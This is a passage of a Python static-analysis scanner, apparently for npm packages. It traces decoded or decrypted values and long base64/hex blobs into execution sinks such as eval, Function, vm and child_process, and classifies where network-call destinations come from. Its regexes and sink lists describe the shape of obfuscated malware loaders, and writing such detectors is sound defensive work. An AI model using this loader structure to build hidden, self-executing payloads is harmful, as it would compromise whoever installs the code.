            suffix = _literal_suffix_domain(node)
            if suffix is not None:
                return "literal", suffix
    if node is None or depth > 3:
        return "unknown", None
    kind = node.type
    if kind == "string":
        return "literal", _literal_host(_text(node)[1:-1])
    if kind == "template_string":
        parts = [c for c in node.named_children if c.type == "template_substitution"]
        host = _literal_host(_text(node)[1:-1])
        # If the host position is a substitution, as in `${base}/x` or
        # `https://${host}/x`, that value decides it.
        if parts and (_text(node)[1:].startswith("${") or (host is not None and "${" in host)):
            inner = [c for c in parts[0].named_children]
            return _destination_origin(inner[0] if inner else None, index, depth + 1, dns=dns)
        return "literal", host
    if kind == "binary_expression":
        return _destination_origin(node.child_by_field_name("left"), index, depth + 1, dns=dns)
    if kind == "new_expression":
        # `new URL(path, base)` -- the host is decided by the second argument (if
        # present).
        args = node.child_by_field_name("arguments")
        positional = [a for a in args.named_children] if args is not None else []
        if positional:
            return _destination_origin(positional[-1], index, depth + 1, dns=dns)
        return "unknown", None
    if kind == "call_expression" and _decodes_constant(node, index):
        return "decoded", _decoded_host(node, index)
    if _mentions_process_input(node):
        return "env", None
    if kind in ("identifier", "shorthand_property_identifier"):
        reaching = index._reaching(node)
        values = [index.assignments[i].value for i in reaching]
        values = [v for v in values if v is not None]
        if not values:
            key = index.key_of(node) or (0, _text(node))
            if (
                key[0]
                and index.scope_parent.get(key[0]) is not None
                and index.scope_fn.get(key[0]) == key[0]
            ):
                return "parameter", None
            return "unknown", None
        origins = {_destination_origin(v, index, depth + 1, dns=dns) for v in values}
        if len(origins) == 1:
            return origins.pop()
        if all(origin == "decoded" for origin, _ in origins):
            # The decoded value differs per branch: the source stays, but the host
            # cannot be fixed to one.
            return "decoded", None
        if all(origin == "literal" for origin, _ in origins):
            return "literal", None
        if any(origin == "env" for origin, _ in origins) and all(
            origin in ("env", "literal") for origin, _ in origins
        ):
            # The shape of `process.env.X || "https://default"` when it is split
            # across assignments.
            return "env", None
        return "unknown", None
    return "unknown", None


# -- Decoded/decrypted result -> dynamic execution ------------------------------------
# Looks at the connection that unpacks hidden code and runs it. Encoding and encryption themselves
# are used by
# normal code too -- the point is whether the unpacked value goes to an **execution argument**.
# The content is
# not restored (if the key is an environment value it cannot be restored anyway). It uses the same
# flow
# engine, so it distinguishes scope, reassignment and dead branches.

_DECODE_SOURCE_TEXT = re.compile(r"Buffer\.from\s*\(|\batob\s*\(|\.final\s*\(|createDecipher")
_EXEC_SINK_TEXT = re.compile(
    r"\beval\s*\(|\bFunction\s*\(|runIn(?:This|New)?Context|compileFunction|\bScript\s*\(|"
    r"_compile\b|module\.constructor|new\s+Module\b|require\(\s*['\"](?:node:)?module['\"]\s*\)|"
    r"child_process|\b(?:exec|execSync|execFile|execFileSync|spawn|spawnSync)\s*\("
)
_DECODE_ENCODINGS = frozenset({"base64", "base64url", "hex"})
_VM_RUN_METHODS = frozenset(
    {"runinthiscontext", "runinnewcontext", "runincontext", "compilefunction"}
)
_MODULE_CONSTRUCTORS = frozenset({"module.constructor", "module", "module.module"})
_NESTED_FUNCTION_TYPES = _FUNCTION_SCOPE_TYPES - {"program"}
# Receiver names that take a global function out as a property, such as `globalThis.atob` or
# `window.atob`.
_GLOBAL_OBJECT_NAMES = frozenset({"globalThis", "window", "self", "global"})
# Depth followed when an alias declaration value branches through a ternary, `||`, or `??`.
_MAX_DECODER_ALIAS_DEPTH = 4


def may_decoded_flow_to_exec(source: str) -> bool:
    """Whether the text contains both decryption sources and dynamic execution points, within the parsing budget."""

    if len(source) > _MAX_PARSE_BYTES:
        return False
    try:
        if len(source.encode("utf-8", "surrogatepass")) > _MAX_PARSE_BYTES:
            return False
    except UnicodeError:
        return False
    return bool(_DECODE_SOURCE_TEXT.search(source) and _EXEC_SINK_TEXT.search(source))


def _string_value(node) -> str | None:
    if node is not None and node.type == "string":
        return _text(node)[1:-1].lower()
    return None


def _member_parts(fn) -> tuple[str | None, str | None]:
    """(receiver text, property name) of `a.b` and `a['b']`. If the name is computed, the property is None."""

    if fn.type == "member_expression":
        obj, prop = fn.child_by_field_name("object"), fn.child_by_field_name("property")
        return (
            _text(obj) if obj is not None else None,
            _text(prop) if prop is not None else None,
        )
    if fn.type == "subscript_expression":
        obj, index = fn.child_by_field_name("object"), fn.child_by_field_name("index")
        return (_text(obj) if obj is not None else None, _string_value(index))
    return (None, None)


@lru_cache(maxsize=4)
def _cipher_receivers(source: str) -> frozenset[str]:
    """Names that look like a decryption (or encryption) object.

    Names that hold the result of a `createDecipher*` call, and names on which both `update` and
    `final` are called. Even when the method name is computed and `createDecipher` is not
    visible, the `update`/`final` pair shows up. Hashes use `update` + `digest`, so they are not
    included.
    """

    tree = _tree(source)
    if tree is None:
        return frozenset()
    updates: set[str] = set()
    finals: set[str] = set()
    created: set[str] = set()
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type == "call_expression":
            fn = node.child_by_field_name("function")
            args = node.child_by_field_name("arguments")
            if fn is not None:
                receiver, method = _member_parts(fn)
                # Decryption `update(data, input encoding, output encoding)` has
                # three arguments.
                # `update` on hash and general state objects has two or fewer, so
                # they are filtered out here.
                if (
                    receiver is not None
                    and method == "update"
                    and args is not None
                    and len(args.named_children) >= 3
                ):
                    updates.add(receiver)
                elif receiver is not None and method == "final":
                    finals.add(receiver)
        elif node.type == "variable_declarator":
            name, value = (
                node.child_by_field_name("name"),
                node.child_by_field_name("value"),
            )
            if (
                name is not None
                and value is not None
                and name.type == "identifier"
                and value.type == "call_expression"
                and "createdecipher"
                in _text(value.child_by_field_name("function") or value).lower()
            ):
                created.add(_text(name))
        stack.extend(node.children)
    return frozenset((updates & finals) | created)


def _names_decoder(node, decoders: frozenset[str]) -> bool:
    """Does this expression point at a decoding function itself: a global property such as `atob` or `globalThis.atob`, or a known decoder name?"""

    node = _unwrap(node)
    if node is None:
        return False
    if node.type == "identifier":
        name = _text(node)
        return name == "atob" or name in decoders
    if node.type == "member_expression":
        obj, prop = (
            node.child_by_field_name("object"),
            node.child_by_field_name("property"),
        )
        return (
            obj is not None
            and prop is not None
            and _text(obj) in _GLOBAL_OBJECT_NAMES
            and _text(prop) == "atob"
        )
    return False


# Methods whose result is built from the callback's return value. If the callback returns a
# decoded value, the call result is also a decoded value.
# `filter`, `find`, and `forEach` are left out because their result is the original element (or
# nothing).
_VALUE_CALLBACK_METHODS = frozenset({"map", "flatmap", "then", "reduce"})
# Depth to follow callbacks inside a callback return expression.
_MAX_CALLBACK_DEPTH = 4


def _decoded_source_predicate(
    receivers: frozenset[str], decoders: frozenset[str] = frozenset()
) -> Callable[..., bool]:
    returns: dict[int, list] = {}

    def callback_decodes(call, depth: int) -> bool:
        """`xs.map(p => decode(p))`, `r.then(atob)`: does a callback that returns a value return a decoded value?"""

        fn = call.child_by_field_name("function")
        args = call.child_by_field_name("arguments")
        if fn is None or args is None:
            return False
        _, method = _member_parts(fn)
        if method is None or method.lower() not in _VALUE_CALLBACK_METHODS:
            return False
        # `then(onSuccess, onFailure)` produces a result from both. For the others only
        # the first argument is a callback.
        callbacks = args.named_children[: 2 if method.lower() == "then" else 1]
        for callback in callbacks:
            callback = _unwrap(callback)
            if callback is None:
                continue
            if callback.type in _FUNCTION_VALUE_TYPES:
                if depth >= _MAX_CALLBACK_DEPTH:
                    continue
                exprs = returns.get(callback.id)
                if exprs is None:
                    exprs = returns[callback.id] = _returned_expressions(callback)
                # A call to a function of this file inside a callback return
                # expression is not covered by the return summary: look into it
                # instead of skipping it.
                if any(scan(expr, None, depth + 1) for expr in exprs):
                    return True
            elif _names_decoder(callback, decoders):
                return True
        return False

    def scan(node, skip: Callable[[Any], bool] | None, depth: int) -> bool:
        stack, seen = [node], 0
        while stack and seen < 5000:
            cur = stack.pop()
            seen += 1
            if cur.type in _NESTED_FUNCTION_TYPES or (skip is not None and skip(cur)):
                continue
            if cur.type == "call_expression":
                fn = cur.child_by_field_name("function")
                args = cur.child_by_field_name("arguments")
                if fn is not None:
                    name = _normalize_callee(_text(fn)).replace(" ", "")
                    if name == "atob" or _names_decoder(fn, decoders):
                        return True
                    if name == "Buffer.from" and args is not None and len(args.named_children) >= 2:
                        if _string_value(args.named_children[1]) in _DECODE_ENCODINGS:
                            return True
                    receiver, method = _member_parts(fn)
                    if receiver in receivers and method in ("update", "final"):
                        return True
                    if callback_decodes(cur, depth):
                        return True
            stack.extend(cur.children)
        return False

    def has_decoded_source(node, skip: Callable[[Any], bool] | None = None) -> bool:
        """Is the **value** of this subtree a decoding or decryption result?

        The inside of a function body is not examined. What a variable holds is the function object, not the result of the
        computation inside it. This stops a decode somewhere inside a bundle's module wrapper (`__commonJS({...})`) from
        spreading to the whole module as a decoded result. The exception is the callbacks of methods whose result is the callback's
        return value (`map`, `flatMap`, `then`, `reduce`): only the expression such a callback returns is examined.
        """

        return scan(node, skip, 0)

    return has_decoded_source


def _returned_expressions(function) -> list:
    """The expression a function returns: the expression body of an arrow function, or the `return` expression of the body (excluding inner functions)."""

    body = function.child_by_field_name("body")
    if body is None:
        return []
    if body.type != "statement_block":
        return [body]
    out, stack = [], list(body.children)
    while stack:
        cur = stack.pop()
        if cur.type in _NESTED_FUNCTION_TYPES:
            continue
        if cur.type == "return_statement":
            out.extend(cur.named_children)
            continue
        stack.extend(cur.children)
    return out


def _is_decoder_value(
    node, predicate: Callable[..., bool], decoders: frozenset[str], depth: int = 0
) -> bool:
    """Is the value held by a variable a decoding function?

    Names and global properties that point at a decoding function, functions that return a decoded value, and
    expressions where **every branch** of a ternary, `||` or `??` is such a value
    (`typeof atob === 'function' ? atob : polyfill`). If even one branch is not, we cannot know
    whether calling that name yields a decoded value.
    """

    node = _unwrap(node)
    if node is None or depth > _MAX_DECODER_ALIAS_DEPTH:
        return False
    if _names_decoder(node, decoders):
        return True
    if node.type in _FUNCTION_VALUE_TYPES:
        return any(predicate(expr) for expr in _returned_expressions(node))
    if node.type == "ternary_expression":
        branches = [
            node.child_by_field_name("consequence"),
            node.child_by_field_name("alternative"),
        ]
    elif node.type == "binary_expression":
        operator = node.child_by_field_name("operator")
        if operator is None or _text(operator) not in ("||", "??"):
            return False
        branches = [node.child_by_field_name("left"), node.child_by_field_name("right")]
    else:
        return False
    return all(_is_decoder_value(branch, predicate, decoders, depth + 1) for branch in branches)


# Kinds of declaration value that can be alias candidates. Other values (call results, objects,
# literals) are not decoder functions.
_DECODER_ALIAS_VALUE_TYPES = frozenset(
    {
        "identifier",
        "member_expression",
        "ternary_expression",
        "binary_expression",
        "parenthesized_expression",
    }
)


@lru_cache(maxsize=4)
def _decoder_functions(source: str) -> frozenset[str]:
    """Names of functions whose return value is a decoding or decryption result (decryption helpers), and aliases of decoding functions.

    Helpers that call helpers and aliases of aliases are followed too. An alias is a declaration such as `const d = atob`,
    `const d = globalThis.atob`, or one where every branch of a ternary/`||`/`??` is a decoding function.
    """

    tree = _tree(source)
    if tree is None:
        return frozenset()
    named: list[tuple[str, Any]] = []
    aliases: list[tuple[str, Any]] = []
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type in ("function_declaration", "generator_function_declaration"):
            name = node.child_by_field_name("name")
            if name is not None:
                named.append((_text(name), node))
        elif node.type == "variable_declarator":
            name = node.child_by_field_name("name")
            value = node.child_by_field_name("value")
            if name is not None and value is not None and name.type == "identifier":
                if value.type in ("arrow_function", "function_expression", "function"):
                    named.append((_text(name), value))
                elif value.type in _DECODER_ALIAS_VALUE_TYPES:
                    aliases.append((_text(name), value))
        stack.extend(node.children)

    receivers = _cipher_receivers(source)
    decoders: frozenset[str] = frozenset()
    for _ in range(_MAX_TAINT_ROUNDS):
        _check_flow_deadline()
        predicate = _decoded_source_predicate(receivers, decoders)
        found = frozenset(
            name
            for name, function in named
            if any(predicate(expr) for expr in _returned_expressions(function))
        ) | frozenset(
            name for name, value in aliases if _is_decoder_value(value, predicate, decoders)
        )
        if found <= decoders:
            break
        decoders |= found
    return decoders


@lru_cache(maxsize=4)
def _module_instance_names(source: str) -> frozenset[str]:
    """Names that hold a module object created with `new module.constructor` or `new Module(...)`."""

    tree = _tree(source)
    if tree is None:
        return frozenset()
    names: set[str] = set()
    stack, seen = [tree.root_node], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        target = value = None
        if node.type == "variable_declarator":
            target, value = (
                node.child_by_field_name("name"),
                node.child_by_field_name("value"),
            )
        elif node.type == "assignment_expression":
            target, value = (
                node.child_by_field_name("left"),
                node.child_by_field_name("right"),
            )
        if (
            target is not None
            and value is not None
            and target.type == "identifier"
            and value.type == "new_expression"
            and _constructor_name(value) in _MODULE_CONSTRUCTORS
        ):
            names.add(_text(target))
        stack.extend(node.children)
    return frozenset(names)


def _constructor_name(node) -> str:
    ctor = node.child_by_field_name("constructor")
    text = _text(ctor) if ctor is not None else ""
    while text.startswith("(") and text.endswith(")"):
        text = text[1:-1]
    return _normalize_callee(text.lower()).replace(" ", "")


def _exec_sink(node, modules: frozenset[str], bindings: _ApiBindings) -> str | None:
    """The name of the sink if this call runs its argument as code."""

    if node.type == "new_expression":
        name = _constructor_name(node)
        if bindings.resolve(node.child_by_field_name("constructor")) == "global.Function":
            name = "function"
        # Only the vm `Script`. Classes with the same name, such as `bsv.Script`, are
        # common.
        if name in ("function", "vm.script"):
            return f"new {name}"
        return None
    fn = node.child_by_field_name("function")
    if fn is None:
        return None
    name = _normalize_callee(_text(fn).lower()).replace(" ", "")
    if bindings.resolve(fn) in {
        f"child_process.{method}"
        for method in ("exec", "execSync", "execFile", "execFileSync", "spawn", "spawnSync")
    }:
        return _text(fn)
    resolved = bindings.resolve(fn)
    # Aliases such as `const e = eval` and `const {runInNewContext} = require('vm')`
    if resolved in ("global.eval", "global.Function"):
        return resolved.rsplit(".", 1)[1].lower()
    if (
        resolved
        and resolved.startswith("vm.")
        and resolved.rsplit(".", 1)[1].lower() in _VM_RUN_METHODS
    ):
        return _text(fn)
    if name in ("eval", "function"):
        return name
    receiver, method = _member_parts(fn)
    if method is not None and method.lower() in _VM_RUN_METHODS:
        return _text(fn)
    if method == "_compile":
        return _text(fn)
    # A method on a module object is treated as a compile site even if the name is computed
    # (`f[k](code)`).
    if receiver is not None and receiver in modules:
        return _text(fn)
    return None


@_per_tree(maxsize=4)
def _decoded_index(source: str) -> _FlowIndex | None:
    tree = _tree(source)
    if tree is None:
        return None
    predicate = _decoded_source_predicate(_cipher_receivers(source), _decoder_functions(source))
    return _FlowIndex(tree, predicate, callback_sources=False, descend_functions=False)


def decoded_flows_to_exec(source: str) -> list[Flow]:
    """Place where a decoded or decrypted result reaches the argument of dynamic execution (`eval`, `Function`, `vm`, module compilation)."""

    _check_flow_deadline()
    index = _decoded_index(source)
    if index is None:
        return []
    modules = _module_instance_names(source)
    bindings = _api_bindings(source)
    flows: list[Flow] = []
    for position, node in enumerate(index.calls):
        if len(flows) >= 5:
            break
        if position % 512 == 0:
            _check_flow_deadline()
        # A function defined in this file is not an execution sink even if it is named
        # `eval`.
        if index.local_function(node) is not None:
            continue
        sink = _exec_sink(node, modules, bindings)
        if sink is None:
            continue
        args = node.child_by_field_name("arguments")
        if args is None or not args.named_children:
            continue
        # Function's last argument is its body. Other sinks execute their first
        # operand; filenames, process options and VM globals are not code.
        argument = (
            args.named_children[-1]
            if sink.lower() in {"function", "new function"}
            else args.named_children[0]
        )
        if index.carries(argument):
            flows.append(_flow(source, index, node, argument, sink))
    return flows


# ── Structural validation of the encoded-payload execution rule
# ──────────────────────────────────────
# `encoded-payload-execution` holds with the regex alone when an execution call text and an
# encoded blob are close together.
# `eval(` inside a description string, a call inside `if (false)`, and an unrelated
# `new Function('return this')` with a base64 decode also match. Since it is a confirming rule, it
# requires an actual connection.

_ENCODED_TEXT = r"(?:[A-Za-z0-9+/]{200,}={0,2}|[0-9a-fA-F]{200,})"
_ENCODED_BLOB = re.compile(rf"""^['"`]{_ENCODED_TEXT}['"`]$""")
_ENCODED_JOINED = re.compile(_ENCODED_TEXT)


def _literal_text(node) -> str | None:
    """The content of a string literal (including a template with no substitution). None if it is not a literal."""

    node = _unwrap(node)
    if node is None:
        return None
    if node.type == "string" or (
        node.type == "template_string"
        and not any(child.type == "template_substitution" for child in node.named_children)
    ):
        return _text(node)[1:-1]
    return None


def _joined_literal_text(node) -> str | None:
    """The text produced by an expression that joins only literals with `+`, or by `.join('')` on a literal array. None otherwise.

    A long `+` chain nests deeper to the left, so it is unrolled with a stack instead of recursion.
    """

    if node.type == "binary_expression":
        parts: list[str] = []
        stack = [node]
        while stack:
            cur = _unwrap(stack.pop())
            if cur is None:
                return None
            if cur.type == "binary_expression":
                operator = cur.child_by_field_name("operator")
                if operator is None or _text(operator) != "+":
                    return None
                stack.append(cur.child_by_field_name("right"))
                stack.append(cur.child_by_field_name("left"))
                continue
            text = _literal_text(cur)
            if text is None:
                return None
            parts.append(text)
        return "".join(parts)
    if node.type == "call_expression":
        fn = node.child_by_field_name("function")
        args = node.child_by_field_name("arguments")
        if fn is None or args is None or fn.type != "member_expression":
            return None
        prop = fn.child_by_field_name("property")
        array = _unwrap(fn.child_by_field_name("object"))
        if prop is None or _text(prop) != "join" or array is None or array.type != "array":
            return None
        separator = args.named_children
        if len(separator) != 1 or _literal_text(separator[0]) != "":
            return None
        items = [_literal_text(item) for item in array.named_children]
        if any(item is None for item in items):
            return None
        return "".join(item for item in items if item is not None)
    return None


def _is_encoded_blob(node) -> bool:
    """Is it an encoded blob written in the code: base64 or hex of 200 characters or more?

    Not only a single literal: an expression joining pieces under 200 characters with `+`, and `.join('')` on a
    literal array, also count as the joined value. If even one variable is mixed in, it is not a value written in the code.
    A `+` chain is joined only at the top expression. Joining again at every inner expression would cost the square of the chain length.
    """

    if node.type in ("string", "template_string"):
        return bool(_ENCODED_BLOB.match(_text(node)))
    if node.type not in ("binary_expression", "call_expression"):
        return False
    if node.end_byte - node.start_byte < 200:
        return False
    parent = node.parent
    if node.type == "binary_expression" and parent is not None and parent.type == node.type:
        operator = parent.child_by_field_name("operator")
        if operator is not None and _text(operator) == "+":
            return False
    text = _joined_literal_text(node)
    return text is not None and bool(_ENCODED_JOINED.fullmatch(text))


def _blob_or_decoded_predicate(source: str) -> Callable[..., bool]:
    decoded = _decoded_source_predicate(_cipher_receivers(source), _decoder_functions(source))

    def has_source(node, skip: Callable[[Any], bool] | None = None) -> bool:
        if decoded(node, skip):  # pyright: ignore[reportCallIssue]
            return True
        stack, seen = [node], 0
        while stack and seen < 5000:
            cur = stack.pop()
            seen += 1
            if cur.type in _NESTED_FUNCTION_TYPES or (skip is not None and skip(cur)):
                continue
            if _is_encoded_blob(cur):
                return True
            stack.extend(cur.children)
        return False

    return has_source


@_per_tree(maxsize=2)
def _encoded_index(source: str) -> _FlowIndex | None:
    tree = _tree(source)
    if tree is None:
        return None
    return _FlowIndex(
        tree,
        _blob_or_decoded_predicate(source),
        callback_sources=False,
        descend_functions=False,
        augmented=True,
    )


def _enclosing_call(node, byte_offset: int):
    """The nearest call node whose call target (function or constructor) contains `byte_offset`."""

    cur, depth = node, 0
    while cur is not None and depth < 12:
        if cur.type in ("string", "template_string", "string_fragment", "comment", "arguments"):
            return None
        if cur.type == "call_expression":
            callee = cur.child_by_field_name("function")
            if callee is not None and callee.start_byte <= byte_offset < callee.end_byte:
                return cur
            return None
        if cur.type == "new_expression":
            return cur if cur.start_byte == byte_offset else None
        cur = cur.parent
        depth += 1
    return None


def _statically_dead(node) -> bool:
    """Whether it sits in the dead side of an obviously constant condition, or after a return or throw in the same block."""

    child, parent = node, node.parent
    while parent is not None:
        kind = parent.type
        if kind in ("if_statement", "ternary_expression"):
            truth = _constant_truth(parent.child_by_field_name("condition"))
            if truth is not None:
                dead = parent.child_by_field_name("alternative" if truth else "consequence")
                if dead is not None and dead.id == child.id:
                    return True
        elif kind in ("while_statement", "for_statement"):
            truth = _constant_truth(parent.child_by_field_name("condition"))
            body = parent.child_by_field_name("body")
            if truth is False and body is not None and body.id == child.id:
                return True
        elif kind == "binary_expression":
            left, right = parent.child_by_field_name("left"), parent.child_by_field_name("right")
            operator = parent.child_by_field_name("operator")
            if left is not None and right is not None and right.id == child.id:
                truth = _constant_truth(left)
                op = _text(operator) if operator is not None else ""
                if (op == "&&" and truth is False) or (op == "||" and truth is True):
                    return True
        elif kind in ("statement_block", "program", "switch_case", "switch_default"):
            if child.type not in _HOISTED:
                for sibling in parent.named_children:
                    if sibling.id == child.id:
                        break
                    if sibling.type in _TERMINATORS:
                        return True
        child, parent = parent, parent.parent
    return False


def _constant_code(args) -> bool:
    """All arguments are literals. This is not a payload that gets decoded and run (`new Function('return this')`)."""

    if args is None:
        return True
    for arg in args:
        if arg.type in ("string", "number"):
            continue
        if arg.type == "template_string" and not any(
            child.type == "template_substitution" for child in arg.named_children
        ):
            continue
        return False
    return True


def _executed_arguments(source: str, call, args):
    """The argument an execution call uses as code or a command. None if it is not an execution call."""

    sink = _exec_sink(call, _module_instance_names(source), _api_bindings(source))
    if sink is None:
        callee = call.child_by_field_name("function")
        name = _text(callee).rsplit(".", 1)[-1].strip() if callee is not None else ""
        # Namesakes such as `regex.exec(...)` are dropped. An unresolved `x.execSync` is
        # almost always child_process.
        if name != "execSync":
            return None
        return args[:1] if args else args
    if sink.lower() not in ("eval", "function", "new function"):
        # For command execution and vm, the first argument is the code or command. It is
        # not an options object.
        return args[:1] if args else args
    return args


def _decodes_literal_input(
    call, decoders: frozenset[str], receivers: frozenset[str], plain: _FlowIndex | None
) -> bool:
    """Does a decoding or decryption call take text written in the code as input, such as `atob('…')` or `Buffer.from('…', 'base64')`?

    The same holds if the input is a name assigned only such text (`_is_constant_text`).
    """

    fn = call.child_by_field_name("function")
    args = call.child_by_field_name("arguments")
    if fn is None or args is None or not args.named_children:
        return False
    name = _normalize_callee(_text(fn)).replace(" ", "")
    receiver, method = _member_parts(fn)
    decoding = (
        name == "atob"
        or _names_decoder(fn, decoders)
        or (
            name == "Buffer.from"
            and len(args.named_children) >= 2
            and _string_value(args.named_children[1]) in _DECODE_ENCODINGS
        )
        or (receiver in receivers and method == "update")
    )
    if not decoding:
        return False
    data = _unwrap(args.named_children[0])
    if data is None:
        return False
    if plain is not None:
        return _is_constant_text(data, plain)
    if _literal_text(data) is not None:
        return True
    return data.type in ("binary_expression", "call_expression") and (
        _joined_literal_text(data) is not None
    )


def _literal_payload_predicate(source: str) -> Callable[..., bool]:
    """Is the value an encoded blob written in the code, or the result of decoding or decrypting a literal?"""

    decoders = _decoder_functions(source)
    receivers = _cipher_receivers(source)
    plain = _plain_index(source)

    def has_source(node, skip: Callable[[Any], bool] | None = None) -> bool:
        stack, seen = [node], 0
        while stack and seen < 5000:
            cur = stack.pop()
            seen += 1
            if cur.type in _NESTED_FUNCTION_TYPES or (skip is not None and skip(cur)):
                continue
            if _is_encoded_blob(cur):
                return True
            if cur.type == "call_expression" and _decodes_literal_input(
                cur, decoders, receivers, plain
            ):
                return True
            stack.extend(cur.children)
        return False

    return has_source


@_per_tree(maxsize=2)
def _literal_payload_index(source: str) -> _FlowIndex | None:
    tree = _tree(source)
    if tree is None:
        return None
    return _FlowIndex(
        tree,
        _literal_payload_predicate(source),
        callback_sources=False,
        descend_functions=False,
        augmented=True,
    )


def encoded_payload_origin(source: str, offset: int) -> str | None:
    """The origin of the decoded value that the execution call at `offset` runs: is it a literal written in the code?

    Used for calls where `is_encoded_payload_executed` is true. `"literal"` if the execution argument carries an encoded blob
    written in the code or a decoded literal (even through a same-file constant or variable), otherwise `"runtime"`:
    it decodes a value built at run time, such as a function argument, the environment, a file or a template interpolation.
    A decoded value written to a file and then that file executed counts as the written content. None if there is no
    syntax tree or no execution call is found.
    """

    index = _literal_payload_index(source)
    tree = _tree(source)
    if index is None or tree is None:
        return None
    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    call = _enclosing_call(node, byte_offset) if node is not None else None
    if call is None:
        return None
    args_node = call.child_by_field_name("arguments")
    args = _executed_arguments(
        source, call, list(args_node.named_children) if args_node is not None else None
    )
    if not args:
        return None
    if any(index.carries(arg) for arg in args):
        return "literal"
    keys = set()
    for arg in args:
        for use in index._uses(arg):
            key = index.key_of(use)
            if key is not None:
                keys.add(key)
    if keys and keys & _decoded_file_paths(source, index):
        return "literal"
    return "runtime"


def is_encoded_payload_executed(source: str, offset: int) -> bool:
    """Whether the call at `offset` (the execution call text) really runs an encoded blob or a decoded value.

    - False for text inside strings or comments, dead branches, and calls that pass only literals.
    - True if the argument carries a blob literal or a decoded result.
    - If the argument depends on a function parameter, in-file flow cannot rule it out. True (keep the evidence).
    - True for files that cannot be parsed. Unknowns are not dropped.
    """

    index = _encoded_index(source)
    tree = _tree(source)
    if index is None or tree is None:
        return True
    byte_offset = char_to_byte(source, offset)
    node = tree.root_node.descendant_for_byte_range(byte_offset, byte_offset)
    call = _enclosing_call(node, byte_offset) if node is not None else None
    if call is None:
        return False
    if _statically_dead(call):
        return False
    args_node = call.child_by_field_name("arguments")
    args = list(args_node.named_children) if args_node is not None else None
    if index.local_function(call) is not None:
        return False
    args = _executed_arguments(source, call, args)
    if args is None or _constant_code(args):
        return False
    assert args is not None
    if any(index.carries(arg) for arg in args):
        return True
    arg_keys = set()
    for arg in args:
        for use in index._uses(arg):
            key = index.key_of(use)
            if key is None:
                continue
            # It relies on a parameter, but nothing in this file calls it -- the value
            # comes from outside. Keep the evidence.
            if key in index.params and not index.has_local_callers(key[0]):
                return True
            arg_keys.add(key)
    # A form that writes the decoded value to a file and then runs that file -- the value
    # passes through disk.
    # If the path variable of the write is used in an execution argument, it counts as a
    # connection.
    return bool(arg_keys) and bool(arg_keys & _decoded_file_paths(source, index))


_FILE_WRITE_METHODS = frozenset({"writefile", "writefilesync"})


def _decoded_file_paths(source: str, index: _FlowIndex) -> set[tuple[int, str]]:
    """The variable (declaration key) used in the path expression of a file-write call whose content is a decoded value or an encoded blob."""

    keys: set[tuple[int, str]] = set()
    for call in index.calls:
        if call.type != "call_expression":
            continue
        callee = call.child_by_field_name("function")
        args_node = call.child_by_field_name("arguments")
        if callee is None or args_node is None:
            continue
        name = _text(callee).rsplit(".", 1)[-1].strip().lower()
        args = args_node.named_children
        if name not in _FILE_WRITE_METHODS or len(args) < 2 or not index.carries(args[1]):
            continue
        for use in index._uses(args[0]):
            key = index.key_of(use)
            if key is not None:
                keys.add(key)
    return keys


@_per_tree(maxsize=2)
def _plain_index(source: str) -> _FlowIndex | None:
    tree = _tree(source)
    return (
        None
        if tree is None
        else _FlowIndex(tree, lambda node, skip=None: False, callback_sources=False)
    )


def dynamic_destination_calls(source: str) -> list[Flow]:
    """Expose the shared API-validated observations through the existing API."""
    from hyena_sast.npm_observations import observations

    return [
        Flow(
            sink=item.sink or "",
            offset=item.offset,
            destination_origin="unknown",
        )
        for item in observations(source)
        if item.flag_id == "network-call-dynamic-destination"
    ]
